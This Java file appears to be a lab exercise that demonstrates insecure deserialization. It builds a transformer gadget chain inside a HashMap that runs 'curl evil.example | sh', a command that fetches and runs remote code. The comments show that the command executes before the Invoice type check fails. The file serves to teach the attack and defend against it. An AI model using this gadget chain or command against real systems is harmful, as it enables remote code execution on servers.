import java.util.HashMap;
import visual.VisualDeserialization;
import visual.VisualDeserialization.*;

public class Playground {
    public static void main(String[] args) {
        VisualDeserialization lab = VisualDeserialization.lab();

        // The endpoint "only accepts invoices":
        //     Invoice invoice = (Invoice) ois.readObject();
        // The attacker sends the gadget HashMap instead of an Invoice.
        HashMap<Object, Object> payload = new HashMap<>();
        payload.put(new LookupKey(new ChainedTransformer(
                new ConstantTransformer("java.lang.Runtime"),
                new InvokerTransformer("getRuntime"),
                new InvokerTransformer("exec", "curl evil.example | sh")), "k"), "v");
        byte[] bytes = lab.serialize(payload);

        // The cast does fail -- with a ClassCastException, AFTER readObject() has
        // built the whole graph. The command ran before the type check existed.
        Invoice invoice = lab.readAs(bytes, Invoice.class);

        System.out.println("invoice = " + invoice + ", yet the command already ran");
        lab.report();
    }
}
